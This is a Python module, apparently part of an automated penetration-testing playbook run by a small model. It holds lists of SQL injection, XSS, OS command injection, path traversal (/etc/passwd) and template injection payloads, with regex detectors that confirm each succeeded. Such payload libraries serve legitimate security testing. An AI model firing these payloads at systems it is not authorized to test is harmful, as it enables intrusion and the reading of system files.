"""Curated payload libraries + success detectors. The playbook tries these
deterministically so the model never has to invent a payload (the reliability
fix for a small model). Verification is still done independently by the validator."""
import re

AUTH = ["' OR 1=1--", "' OR '1'='1'--", "' OR 1=1#", "admin'--", "') OR ('1'='1'--"]
SQLI = ["'", "1'", "1' OR '1'='1'--", "1' AND '1'='2", "1' UNION SELECT NULL--", "1');--"]
XSS = ["<script>alert(1)</script>", "<iframe src=javascript:alert(1)>",
       "\"><script>alert(1)</script>", "<img src=x onerror=alert(1)>"]

# os command injection — payloads append a command whose output is unmistakable
CMD = ["; id", "| id", "`id`", "$(id)", "& id", "%0aid", "; uname -a"]

# path traversal / local file inclusion — try to read /etc/passwd
LFI = ["../../../../../../etc/passwd", "../../../../etc/passwd",
       "..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd", "/etc/passwd",
       "....//....//....//....//etc/passwd"]

# server-side template injection — a distinctive product so "evaluated" is obvious
SSTI = ["{{1337*31337}}", "${1337*31337}", "<%= 1337*31337 %>", "#{1337*31337}", "*{1337*31337}"]

_JWT = re.compile(r"eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+")
_SQLERR = re.compile(r"(SQLITE_ERROR|incomplete input|unrecognized token|SQL syntax|"
                     r"SQLSTATE|sqlite3\.\w+Error|near \"[^\"]*\": syntax error)", re.I)
_CMD_RE = re.compile(r"uid=\d+\([^)]+\)\s+gid=\d+")   # output of `id`
_LFI_RE = re.compile(r"root:.*?:0:0:")                # /etc/passwd signature
_SSTI_RESULT = "41890969"                            # 1337 * 31337

def has_jwt(s):
    return bool(_JWT.search(s or ""))

def has_sqlerror(s):
    return bool(_SQLERR.search(s or ""))

def reflected(payload, s):
    return payload in (s or "")

def cmd_exec(s):
    return bool(_CMD_RE.search(s or ""))

def lfi_read(s):
    return bool(_LFI_RE.search(s or ""))

def ssti_eval(payload, s):
    s = s or ""
    # the arithmetic result must be present AND not merely the raw payload reflected
    return _SSTI_RESULT in s and payload not in s

